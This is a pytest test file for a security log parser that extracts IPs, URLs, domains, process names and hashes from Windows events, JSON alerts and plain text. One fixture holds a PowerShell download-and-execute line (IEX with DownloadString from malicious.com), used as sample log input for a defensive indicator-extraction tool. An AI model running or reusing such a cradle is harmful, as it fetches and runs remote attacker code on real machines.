import time

import pytest
from src.parser import LogParser

def test_parse_windows_event():
    log = """
    Event ID: 4625
    Level: Error
    Source: Microsoft-Windows-Security-Auditing
    Message: An account failed to log on.
    IP Address: 10.0.0.1
    """
    parsed = LogParser.parse_windows_event(log)
    assert parsed["event_id"] == "4625"
    assert parsed["level"] == "Error"
    assert "10.0.0.1" in parsed["extracted_fields"]["ips"]


def test_parse_json_alert():
    log = '{"event": "malware", "ip": "192.168.1.5"}'
    parsed = LogParser.parse_json_alert(log)
    assert parsed["json_data"]["event"] == "malware"
    assert "192.168.1.5" in parsed["extracted_fields"]["ips"]


def test_parse_generic():
    log = "Suspicious process: powershell.exe from 172.16.0.2"
    parsed = LogParser.parse_generic(log)
    assert "powershell.exe" in parsed["extracted_fields"]["processes"]
    assert "172.16.0.2" in parsed["extracted_fields"]["ips"]


def test_indicators_from_readme_example():
    log = (
        r"Process: C:\Windows\System32\powershell.exe "
        "IEX(New-Object Net.WebClient).DownloadString('http://malicious.com/script') "
        "from 192.168.1.100, not 999.999.999.999 (see https://a.example/x_(1))."
    )
    fields = LogParser.parse_generic(log)["extracted_fields"]
    assert fields["ips"] == ["192.168.1.100"]
    assert fields["urls"] == ["http://malicious.com/script", "https://a.example/x_(1)"]
    assert fields["processes"] == ["powershell.exe"]
    assert "malicious.com" in fields["domains"]
    assert "powershell.exe" not in fields["domains"]


def test_json_alert_is_decoded_and_fully_extracted():
    log = r'{"a": {"cmd": ["evil.exe", "x\n\u0072ansomware"]}, "h": "%s"}' % ("a" * 64)
    parsed = LogParser.parse(log)
    assert "ransomware" in parsed["cleaned_text"]
    assert parsed["extracted_fields"]["processes"] == ["evil.exe"]
    assert parsed["extracted_fields"]["hashes"] == ["a" * 64]


@pytest.mark.parametrize("log", ['{"broken": ', "[ALERT] ransomware", "[" * 100_000])
def test_text_that_only_looks_like_json(log):
    parsed = LogParser.parse(log)
    assert parsed["json_data"] is None
    assert parsed["cleaned_text"]


def test_clean_text_removes_all_escape_sequences():
    assert LogParser.clean_text("\x1b]0;title\x07\x1b[2J\x1b[31mred\x1b[0m\r\n x") == "red x"


@pytest.mark.parametrize("unit", ["a-", "a.", "a", "http://", "1.", "\x1b]", ")"])
def test_extraction_time_is_linear(unit):
    # "a-" * 4000 took about 3 s before; 25x more input must stay fast.
    start = time.perf_counter()
    LogParser.parse_generic("http://a.example/" + unit * 100_000)
    assert time.perf_counter() - start < 5
